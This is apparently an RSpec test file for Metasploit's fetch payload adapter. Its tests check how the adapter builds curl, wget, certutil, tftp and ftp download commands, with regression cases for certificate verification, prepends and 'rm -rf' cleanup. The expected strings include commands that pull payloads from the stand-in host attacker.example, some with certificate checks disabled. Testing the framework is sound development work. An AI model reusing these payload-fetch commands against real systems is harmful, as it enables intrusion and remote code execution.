require 'spec_helper'
require 'tempfile'

RSpec.describe Msf::Payload::Adapter::Fetch do
  let(:harness_class) do
    Class.new do
      include Msf::Payload::Adapter::Fetch

      def initialize; end

      def fetch_protocol
        'HTTP'
      end

      def download_uri(_uri)
        'attacker.example:8080/payload_uri'
      end

      def _remote_destination
        '/tmp/payload'
      end

      def _execute_add(get_file_cmd)
        get_file_cmd
      end
    end
  end

  subject(:harness) { harness_class.new }

  # curl and wget both append the same dynamic-arch query string, and it must
  # stay byte-for-byte in sync with what #identify_arch
  # (lib/msf/core/payload/adapter/fetch/server/http.rb) expects to parse back out.
  shared_examples 'a dynamic-arch aware fetch command' do |method|
    it 'omits the arch/endian query string when dynamic_arch is false' do
      cmd = harness.public_send(method, 'payload_uri', false)
      expect(cmd).not_to include('?arch=')
    end

    it 'appends the exact arch/endian query string the fetch HTTP handler expects' do
      cmd = harness.public_send(method, 'payload_uri', true)
      expect(cmd).to include('?arch=$(uname -m)\&endian=$(printf %d \\\'$(head -c6 /bin/sh|tail -c1))')
    end

    it 'produces a shell fragment that resolves to a real arch/endian pair when executed' do
      cmd = harness.public_send(method, 'payload_uri', true)
      suffix = cmd[/\?arch=.*\)\)/]

      resolved = Tempfile.create('fetch_endian_probe') do |f|
        f.write("echo #{suffix}\n")
        f.flush
        `sh #{f.path}`.strip
      end

      expect(resolved).to match(/\A\?arch=\S+&endian=[12]\z/)

      query_string = resolved.sub(/\A\?/, '').split('&').each_with_object({}) do |pair, h|
        k, v = pair.split('=', 2)
        h[k] = v
      end
      expect(query_string['arch']).to eq(`uname -m`.strip)
    end
  end

  describe '#_generate_curl_command' do
    include_examples 'a dynamic-arch aware fetch command', :_generate_curl_command
  end

  describe '#_generate_wget_command' do
    include_examples 'a dynamic-arch aware fetch command', :_generate_wget_command
  end

  # Regression coverage for the bug fixed by "apply prepends properly in fetch
  # payloads": #generate_complete used to be the inherited
  # `apply_prepends(generate)`, which ran apply_prepends a *second* time over
  # the fetch/wget/curl shell command string returned by #generate (mangling
  # it), while the served payload binary itself never got its prepend stub
  # applied at all. The fix bakes apply_prepends into the two #generate call
  # sites that build the actual payload bytes, and makes #generate_complete a
  # plain passthrough to #generate.
  describe '#generate and #generate_complete' do
    let(:raw_generator) do
      Module.new do
        # Stands in for the underlying stager/stage #generate that Fetch's
        # #generate calls via `super`.
        def generate(_opts = {})
          'RAWBYTES'
        end

        # Stands in for the real Windows/Linux::Prepends#apply_prepends that
        # Fetch's #generate calls via `apply_prepends`.
        def apply_prepends(raw)
          "PREPENDED[#{raw}]"
        end
      end
    end

    let(:generate_harness_class) do
      Class.new do
        def initialize
          @datastore = { 'FETCH_PIPE' => false }
        end

        attr_reader :datastore, :srv_resources

        def module_info
          { 'AdaptedArch' => 'x86', 'AdaptedPlatform' => 'linux' }
        end

        def srvuri
          'test_uri'
        end

        def generate_payload_exe(opts)
          opts[:code]
        end

        def generate_fetch_commands(uri:, dynamic_arch:)
          "CMD(uri=#{uri},dynamic_arch=#{dynamic_arch})"
        end

        def vprint_status(_msg); end
      end
    end

    subject(:harness) do
      generate_harness_class.include(raw_generator).include(Msf::Payload::Adapter::Fetch).new
    end

    describe '#generate' do
      context 'when generating the initial payload (opts[:dynamic_arch] is nil)' do
        it 'applies prepends to the payload bytes before serving them, not to the returned command' do
          cmd = harness.generate

          expect(harness.srv_resources.last[:data]).to eq('PREPENDED[RAWBYTES]')
          expect(cmd).to eq('CMD(uri=test_uri,dynamic_arch=false)')
        end
      end

      context 'when generating the arch-resolved payload for an on-demand dynamic-arch request' do
        it 'applies prepends to the resolved payload bytes' do
          result = harness.generate(dynamic_arch: true, arch: 'mipsle')

          expect(result).to eq('PREPENDED[RAWBYTES]')
        end
      end
    end

    describe '#generate_complete' do
      it 'delegates to #generate without applying prepends a second time' do
        call_count = 0
        allow(harness).to receive(:apply_prepends) do |raw|
          call_count += 1
          "PREPENDED[#{raw}]"
        end

        result = harness.generate_complete

        expect(call_count).to eq(1)
        expect(result).to eq('CMD(uri=test_uri,dynamic_arch=false)')
      end
    end
  end

  # Regression coverage for #20453: the certutil fetch path never read
  # FETCH_CHECK_CERT, so an HTTPS fetch always failed - even when the operator
  # had opted in and supplied a trusted certificate. certutil has no insecure
  # mode, so the correct behaviour (mirroring the GET path) is to require
  # FETCH_CHECK_CERT for HTTPS, then build the HTTPS command when it is set.
  describe '#_generate_certutil_command' do
    let(:harness_class) do
      Class.new do
        include Msf::Payload::Adapter::Fetch

        def initialize(check_cert:)
          @datastore = { 'FETCH_CHECK_CERT' => check_cert }
        end
        attr_reader :datastore

        def fetch_protocol
          'HTTPS'
        end

        def download_uri(_uri)
          'attacker.example:8443/payload_uri'
        end

        def _remote_destination
          'C:\\Users\\Public\\payload'
        end

        def _execute_add(get_file_cmd)
          get_file_cmd
        end

        def fail_with(_reason, msg = nil)
          raise Msf::Exploit::Failed, msg
        end

        def print_error(_msg); end
      end
    end

    context 'when FETCH_CHECK_CERT is not set' do
      subject(:harness) { harness_class.new(check_cert: false) }

      it 'fails and points the operator at a resolution (enable cert check, or use HTTP/CURL)' do
        expect { harness.send(:_generate_certutil_command, 'payload_uri') }
          .to raise_error(Msf::Exploit::Failed, /FETCH_CHECK_CERT must be true.*(?:HTTP|CURL)/m)
      end
    end

    context 'when FETCH_CHECK_CERT is set' do
      subject(:harness) { harness_class.new(check_cert: true) }

      it 'builds an HTTPS certutil fetch command' do
        cmd = harness.send(:_generate_certutil_command, 'payload_uri')
        expect(cmd).to include('certutil -urlcache -f https://attacker.example:8443/payload_uri')
      end
    end
  end

  describe '#_generate_tftp_command' do
    let(:harness_class) do
      Class.new do
        include Msf::Payload::Adapter::Fetch

        def initialize
          @datastore = {
            'FETCH_SRVPORT' => 69,
            'FETCH_WRITABLE_DIR' => '',
            'FETCH_FILENAME' => '',
            'FETCH_FILELESS' => 'none',
            'FETCH_DELETE' => false
          }
        end
        attr_accessor :datastore

        def fetch_protocol
          'TFTP'
        end

        def windows?
          false
        end

        def srvhost
          'attacker.example'
        end
      end
    end

    subject(:harness) { harness_class.new }

    it 'does not append a cleanup step when FETCH_DELETE is not set' do
      cmd = harness.send(:_generate_tftp_command, 'payload_uri')
      expect(cmd).not_to include('rm -rf')
    end

    it 'appends a delete cleanup step, like the generic (non-tftp) fetch path does, when FETCH_DELETE is set' do
      harness.datastore['FETCH_DELETE'] = true
      cmd = harness.send(:_generate_tftp_command, 'payload_uri')
      expect(cmd).to include('rm -rf ./payload_uri')
    end

    context 'when FETCH_FILELESS is shell-search' do
      before do
        harness.datastore['FETCH_FILELESS'] = 'shell-search'
        harness.datastore['FETCH_DELETE'] = true
        allow(harness).to receive(:linux?).and_return(true)
      end

      it 'still runs the delete cleanup on the fail-safe fallback path' do
        cmd = harness.send(:_generate_tftp_command, 'payload_uri')
        expect(cmd).to include('rm -rf ./payload_uri')
      end

      it 'closes the fail-safe if-block with a semicolon rather than corrupting the rm -rf argument list' do
        # Concatenating the cleanup directly in front of the fail-safe
        # branch's closing ` fi` without a separator would make `fi` a
        # second argument to `rm -rf` instead of closing the if-block.
        cmd = harness.send(:_generate_tftp_command, 'payload_uri')
        expect(cmd).to include('rm -rf ./payload_uri; fi')
        expect(cmd).not_to include('rm -rf ./payload_uri fi')
      end
    end
  end

  # Regression coverage for curl honoring FETCH_CHECK_CERT over HTTPS. The
  # HTTPS branch used to hardcode `curl -sko` (-k disables certificate
  # verification), so setting FETCH_CHECK_CERT had no effect for curl even
  # though GET and TNFTP already respected it.
  describe '#_generate_curl_command HTTPS certificate verification' do
    let(:harness_class) do
      Class.new do
        include Msf::Payload::Adapter::Fetch

        def initialize
          @datastore = { 'FETCH_CHECK_CERT' => false }
        end
        attr_accessor :datastore

        def fetch_protocol
          'HTTPS'
        end

        def download_uri(_uri)
          'attacker.example:8080/payload_uri'
        end

        def _remote_destination
          '/tmp/payload'
        end

        def _execute_add(get_file_cmd)
          get_file_cmd
        end
      end
    end

    subject(:harness) { harness_class.new }

    it 'skips certificate verification with -k when FETCH_CHECK_CERT is false' do
      cmd = harness.send(:_generate_curl_command, 'payload_uri', false)
      expect(cmd).to include('curl -sko ')
    end

    it 'verifies the certificate (no -k) when FETCH_CHECK_CERT is true' do
      harness.datastore['FETCH_CHECK_CERT'] = true
      cmd = harness.send(:_generate_curl_command, 'payload_uri', false)
      expect(cmd).to include('curl -so ')
      expect(cmd).not_to include('-sko')
    end
  end

  # Regression coverage for the FETCH_PIPE curl path (Msf::Payload::Adapter::
  # Fetch::Pipe#_generate_curl_pipe), which used to hardcode `curl -sk`
  # (-k disables certificate verification) and so ignored FETCH_CHECK_CERT even
  # though the non-pipe curl path honored it.
  describe '#_generate_curl_pipe HTTPS certificate verification' do
    let(:harness_class) do
      Class.new do
        include Msf::Payload::Adapter::Fetch::Pipe

        def initialize
          @datastore = { 'FETCH_CHECK_CERT' => false }
        end
        attr_accessor :datastore

        def fetch_protocol
          'HTTPS'
        end

        def windows?
          false
        end

        def srvnetloc
          'attacker.example:8080'
        end
      end
    end

    subject(:harness) { harness_class.new }

    it 'keeps -k (insecure) when FETCH_CHECK_CERT is false' do
      cmd = harness.send(:_generate_curl_pipe, 'pipe_uri')
      expect(cmd).to include('curl -sk https://')
    end

    it 'drops -k when FETCH_CHECK_CERT is true' do
      harness.datastore['FETCH_CHECK_CERT'] = true
      cmd = harness.send(:_generate_curl_pipe, 'pipe_uri')
      expect(cmd).to include('curl -s https://')
      expect(cmd).not_to include('-sk')
    end
  end

  # Regression coverage for wget honoring FETCH_CHECK_CERT over HTTPS. The HTTPS
  # branch used to hardcode `--no-check-certificate` (disabling verification),
  # so setting FETCH_CHECK_CERT had no effect for wget even though curl, GET,
  # and TNFTP already respected it.
  describe '#_generate_wget_command HTTPS certificate verification' do
    let(:harness_class) do
      Class.new do
        include Msf::Payload::Adapter::Fetch

        def initialize
          @datastore = { 'FETCH_CHECK_CERT' => false }
        end
        attr_accessor :datastore

        def fetch_protocol
          'HTTPS'
        end

        def download_uri(_uri)
          'attacker.example:8080/payload_uri'
        end

        def _remote_destination
          '/tmp/payload'
        end

        def _execute_add(get_file_cmd)
          get_file_cmd
        end
      end
    end

    subject(:harness) { harness_class.new }

    it 'skips certificate verification with --no-check-certificate when FETCH_CHECK_CERT is false' do
      cmd = harness.send(:_generate_wget_command, 'payload_uri', false)
      expect(cmd).to include('--no-check-certificate')
    end

    it 'verifies the certificate (no --no-check-certificate) when FETCH_CHECK_CERT is true' do
      harness.datastore['FETCH_CHECK_CERT'] = true
      cmd = harness.send(:_generate_wget_command, 'payload_uri', false)
      expect(cmd).to include('wget -qO ')
      expect(cmd).not_to include('--no-check-certificate')
    end
  end

  # Regression coverage for the FETCH_PIPE wget path
  # (Msf::Payload::Adapter::Fetch::Pipe#_generate_wget_pipe), which likewise
  # hardcoded `--no-check-certificate` and ignored FETCH_CHECK_CERT.
  describe '#_generate_wget_pipe HTTPS certificate verification' do
    let(:harness_class) do
      Class.new do
        include Msf::Payload::Adapter::Fetch::Pipe

        def initialize
          @datastore = { 'FETCH_CHECK_CERT' => false }
        end
        attr_accessor :datastore

        def fetch_protocol
          'HTTPS'
        end

        def windows?
          false
        end

        def srvnetloc
          'attacker.example:8080'
        end
      end
    end

    subject(:harness) { harness_class.new }

    it 'keeps --no-check-certificate when FETCH_CHECK_CERT is false' do
      cmd = harness.send(:_generate_wget_pipe, 'pipe_uri')
      expect(cmd).to include('--no-check-certificate')
    end

    it 'drops --no-check-certificate when FETCH_CHECK_CERT is true' do
      harness.datastore['FETCH_CHECK_CERT'] = true
      cmd = harness.send(:_generate_wget_pipe, 'pipe_uri')
      expect(cmd).to include('wget -qO- https://')
      expect(cmd).not_to include('--no-check-certificate')
    end
  end

  # Regression coverage for the ftp and tnftp commands honoring
  # FETCH_CHECK_CERT over HTTPS. Both clients verify the server certificate
  # unless FTPSSLNOVERIFY is set. tnftp already set it when FETCH_CHECK_CERT
  # was false, but the ftp command never did, so an HTTPS fetch with the
  # default self-signed certificate failed.
  %w[ftp tnftp].each do |client|
    describe "#_generate_#{client}_command HTTPS certificate verification" do
      let(:harness_class) do
        Class.new do
          include Msf::Payload::Adapter::Fetch

          def initialize
            @datastore = { 'FETCH_CHECK_CERT' => false }
          end
          attr_accessor :datastore

          def fetch_protocol
            'HTTPS'
          end

          def windows?
            false
          end

          def download_uri(_uri)
            'attacker.example:8080/payload_uri'
          end

          def _remote_destination_nix
            '/tmp/payload'
          end

          def _execute_add(get_file_cmd)
            get_file_cmd
          end
        end
      end

      subject(:harness) { harness_class.new }

      let(:command) { harness.send(:"_generate_#{client}_command", 'payload_uri') }

      it 'skips certificate verification with FTPSSLNOVERIFY when FETCH_CHECK_CERT is false' do
        expect(command).to eq("FTPSSLNOVERIFY=1 #{client} -Vo /tmp/payload https://attacker.example:8080/payload_uri")
      end

      it 'verifies the certificate (no FTPSSLNOVERIFY) when FETCH_CHECK_CERT is true' do
        harness.datastore['FETCH_CHECK_CERT'] = true
        expect(command).to eq("#{client} -Vo /tmp/payload https://attacker.example:8080/payload_uri")
      end
    end
  end
end
